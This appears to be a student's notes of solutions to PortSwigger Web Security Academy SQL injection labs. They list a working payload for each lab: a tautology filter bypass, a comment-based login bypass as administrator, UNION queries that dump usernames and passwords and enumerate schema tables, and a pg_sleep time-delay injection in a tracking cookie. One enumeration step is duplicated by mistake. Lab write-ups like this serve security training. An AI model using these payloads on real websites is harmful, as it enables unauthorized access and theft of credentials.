# SQL injection with PortSwigger

## Task 1: Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

'''
This the main url:
https://0af3008d0354b9cd807f7b3b000200a7.web-security-academy.net/

And when you select 'Corporate gifts', you get this: https://0af3008d0354b9cd807f7b3b000200a7.web-security-academy.net/filter?category=Corporate+gifts


Answer (+OR+1=1--)
https://0af3008d0354b9cd807f7b3b000200a7.web-security-academy.net/filter?category=Corporate+gifts'+OR+1=1--
'''

## Task2: Lab: SQL injection vulnerability allowing login bypass
'''
set username to 'administrator'--'
and password to anything
'''

## Task3: SQL injection UNION attack, determining the number of columns returned by the query
'''
setting category to +UNION+SELECT+NULL,NULL--
'''

## Task: SQL injection UNION attack, retrieving multiple values in a single column
'''
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
'''

## Task: SQL injection attack, querying the database type and version on MySQL and Microsoft
'''
'+UNION+SELECT+@@version,+NULL#
'''

## Task: listing the database contents on non-Oracle databases
'''
1. '+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--

2. '+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--

3. '+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--
'''

## Task: Blind SQL injection with time delays and information retrieval
'''
Blind SQL injection with time delays and information retrieval
Cookie: TrackingId=MDD'||pg_sleep(10)--    - Gives a 10sec delay if page is opend to time delay injection
'''

## Other injections

| Task | Injection | More |
| :--- | :--- | :--- |
| **SQL injection UNION attack, retrieving data from other tables** | '+UNION+SELECT+username,+password+FROM+users-- | use `Burp Suite` |



